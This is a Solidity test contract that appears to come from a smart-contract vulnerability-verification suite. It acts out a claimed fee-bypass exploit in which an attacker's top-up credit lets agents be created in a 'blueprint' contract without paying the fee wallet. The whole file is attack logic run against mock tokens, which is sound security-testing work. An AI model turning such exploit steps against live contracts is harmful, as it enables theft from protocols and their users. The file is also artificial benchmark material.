// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L01_r4 is ExhibitHarness {
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        address attacker = makeAddr("attacker");
        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));

        // Attacker tops up 1000e18 (paying real tokens), building a large
        // userTopUpMp credit, but then holds NO further token balance.
        mockToken.mint(attacker, 1000e18);

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1000e18);
        vm.stopPrank();

        // Attacker's token balance is now zero, but userTopUpMp[attacker] == 1000e18.
        // Claim: this credit lets the attacker create agents without paying.
        assertEq(mockToken.balanceOf(attacker), 0, "attacker should hold no tokens");
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), 1000e18, "credit not recorded");

        uint256 feeBalBefore = mockToken.balanceOf(feeWallet);

        // If the claimed vulnerability existed, this call would succeed using the
        // userTopUpMp credit and the fee wallet would gain nothing.
        vm.startPrank(attacker);
        bytes32 reqId = blueprint.createAgentWithToken(
            keccak256("attacker-project"),
            "proposal",
            address(0),
            "https://server.crestal.network",
            address(mockToken)
        );
        vm.stopPrank();

        assertTrue(reqId != 0, "agent creation failed");
        assertEq(
            mockToken.balanceOf(feeWallet) - feeBalBefore,
            0,
            "fee wallet charged despite userTopUpMp credit: fees bypassed"
        );
    }
}
